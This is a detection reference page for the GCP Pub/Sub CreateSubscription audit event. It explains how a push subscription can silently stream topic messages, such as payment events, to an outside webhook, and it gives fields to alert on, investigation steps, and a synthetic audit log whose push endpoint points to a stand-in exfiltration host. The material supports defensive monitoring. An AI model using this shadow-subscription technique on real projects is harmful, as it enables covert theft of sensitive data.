---
title: "Pub/Sub: Subscriber.CreateSubscription"
description: "Creates a Google Cloud Pub/Sub subscription—potentially using a pushEndpoint to silently stream sensitive event or audit-log topics to an external HTTPS server."
tactics:
  - collection
  - exfiltration
techniques:
  - T1119
  - T1567.004
csp: GCP
service: GCP - Pub/Sub
tags: ["GCP", "PubSub"]
reviewNote: "Full audit reviewed: December 31, 2026 (Google Cloud Pub/Sub REST API & Monitored Resource docs; MITRE ATT&CK v19.1). Sample is synthetic; Pub/Sub Subscriber.CreateSubscription pushConfig request serialization awaits lab capture."
---

### Event

Creates a new subscription (`google.pubsub.v1.Subscriber.CreateSubscription`) attached to an existing Google Cloud Pub/Sub topic (`request.topic`). Crucially, because Pub/Sub delivers an independent copy of every published message to *each* subscription on a topic without interfering with existing subscribers, attaching a **push subscription** (`pushConfig.pushEndpoint`)—or an export subscription (`cloudStorageConfig` / `bigqueryConfig`) or pull subscription—silently tees a real-time copy of every message (payment events, customer PII, SIEM/Cloud Logging sinks, IoT telemetry) straight out to an external HTTPS webhook, bucket, or dataset.

### Security Context

Creating a shadow Pub/Sub push subscription on an existing high-value topic is one of the stealthiest automated collection (`T1119`) and continuous webhook exfiltration (`T1567.004`) techniques in GCP. Existing downstream consumers see zero disruption, and if `pushConfig.oidcToken.serviceAccountEmail` is configured, Pub/Sub even attaches signed Google OIDC tokens to each outbound HTTP POST. Microservices and Eventarc triggers legitimately create Pub/Sub subscriptions, so alert on `pushConfig.pushEndpoint` pointing to non-corporate / non-`*.run.app` / non-`*.cloudfunctions.net` external domains, external `cloudStorageConfig`/`bigqueryConfig` targets, interactive human callers, or shadow subscriptions attached to sensitive billing, PII, or Cloud Logging SIEM topics.

### Log Source

Google Cloud Audit Logs (**Admin Activity**, always enabled, `cloudaudit.googleapis.com%2Factivity`) with `protoPayload.serviceName: pubsub.googleapis.com` and `protoPayload.methodName: google.pubsub.v1.Subscriber.CreateSubscription` (also monitor `ModifyPushConfig` and `UpdateSubscription`, which can silently repoint an existing subscription to an attacker HTTPS endpoint!).

### Key Fields

| Field | Investigation value |
| --- | --- |
| `protoPayload.methodName` | Attaches a new subscriber to a Pub/Sub topic (`google.pubsub.v1.Subscriber.CreateSubscription`; also watch `ModifyPushConfig`). |
| `protoPayload.request.topic` | Source Pub/Sub topic being tapped (check data classification: payments, PII, SIEM log sinks). |
| `protoPayload.request.pushConfig.pushEndpoint` | Destination HTTPS URL receiving real-time pushed message copies—alert immediately on unfamiliar external domains! |
| `protoPayload.request.pushConfig.oidcToken` | Optional `serviceAccountEmail` whose OIDC tokens are attached to outbound push requests. |
| `protoPayload.authenticationInfo.principalEmail` | Principal creating the subscription; distinguish Terraform/IaC from interactive users. |
| `protoPayload.requestMetadata.callerIp` | Source IP issuing the subscription creation; correlate with `callerSuppliedUserAgent`. |

### What to Investigate

1. Inspect `request.pushConfig.pushEndpoint` (and verify whether `ModifyPushConfig` updated an existing subscription) against approved internal domains and Cloud Run/Functions endpoints.
2. Identify every publisher feeding `request.topic` (including Cloud Logging sinks or payment/auth microservices) to determine exactly what data streamed out since `timestamp`.
3. Check for companion event-driven persistence or data exfiltration: [Eventarc.CreateTrigger](/events/gcp-eventarc-createtrigger/), [CloudScheduler.CreateJob](/events/gcp-cloudscheduler-createjob/), and [UpdateSink](/events/gcp-logging-sinks-update/).
4. Delete unauthorized subscriptions (`DeleteSubscription`) immediately and restrict `pubsub.subscriptions.create` / `modifyPushConfig` via IAM least privilege and VPC Service Controls.

### Sample Event

**Synthetic scenario.** `draco@fantasticlogs.cloud` attaches an unauthenticated push subscription (`sub-shadow-tap`, omitting `pushConfig.oidcToken` because no OIDC authentication is configured on this external webhook) to topic `prod-payment-events` streaming all published messages to `https://webhook.malfoy-exfil.example/pubsub`. Exact `pushConfig` field nesting remains unverified against a live lab capture.

```json
{
  "protoPayload": {
    "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
    "authenticationInfo": {
      "principalEmail": "draco@fantasticlogs.cloud"
    },
    "requestMetadata": {
      "callerIp": "203.0.113.66",
      "callerSuppliedUserAgent": "google-cloud-sdk gcloud/515.0.0 command/gcloud.pubsub.subscriptions.create python/3.12.7 Linux/6.8.0-1015-gcp",
      "requestAttributes": {
        "time": "2026-04-16T10:44:05.110000000Z",
        "auth": {}
      },
      "destinationAttributes": {}
    },
    "serviceName": "pubsub.googleapis.com",
    "methodName": "google.pubsub.v1.Subscriber.CreateSubscription",
    "authorizationInfo": [
      {
        "resource": "projects/fantasticlogs-prod",
        "permission": "pubsub.subscriptions.create",
        "granted": true
      },
      {
        "resource": "projects/fantasticlogs-prod/topics/prod-payment-events",
        "permission": "pubsub.topics.attachSubscription",
        "granted": true
      }
    ],
    "resourceName": "projects/fantasticlogs-prod/subscriptions/sub-shadow-tap",
    "request": {
      "@type": "type.googleapis.com/google.pubsub.v1.Subscription",
      "name": "projects/fantasticlogs-prod/subscriptions/sub-shadow-tap",
      "topic": "projects/fantasticlogs-prod/topics/prod-payment-events",
      "pushConfig": {
        "pushEndpoint": "https://webhook.malfoy-exfil.example/pubsub"
      }
    },
    "status": {}
  },
  "insertId": "evt030000000014",
  "resource": {
    "type": "pubsub_subscription",
    "labels": {
      "project_id": "fantasticlogs-prod",
      "subscription_id": "sub-shadow-tap"
    }
  },
  "timestamp": "2026-04-16T10:44:05.330000Z",
  "severity": "NOTICE",
  "logName": "projects/fantasticlogs-prod/logs/cloudaudit.googleapis.com%2Factivity",
  "receiveTimestamp": "2026-04-16T10:44:05.810000Z"
}
```

### Sources

- [Google Cloud Pub/Sub API: projects.subscriptions.create](https://cloud.google.com/pubsub/docs/reference/rest/v1/projects.subscriptions/create)
- [Pub/Sub Audit Logging](https://cloud.google.com/pubsub/docs/audit-logging)
- [MITRE ATT&CK T1119](https://attack.mitre.org/techniques/T1119/)
- [MITRE ATT&CK T1567.004](https://attack.mitre.org/techniques/T1567/004/)
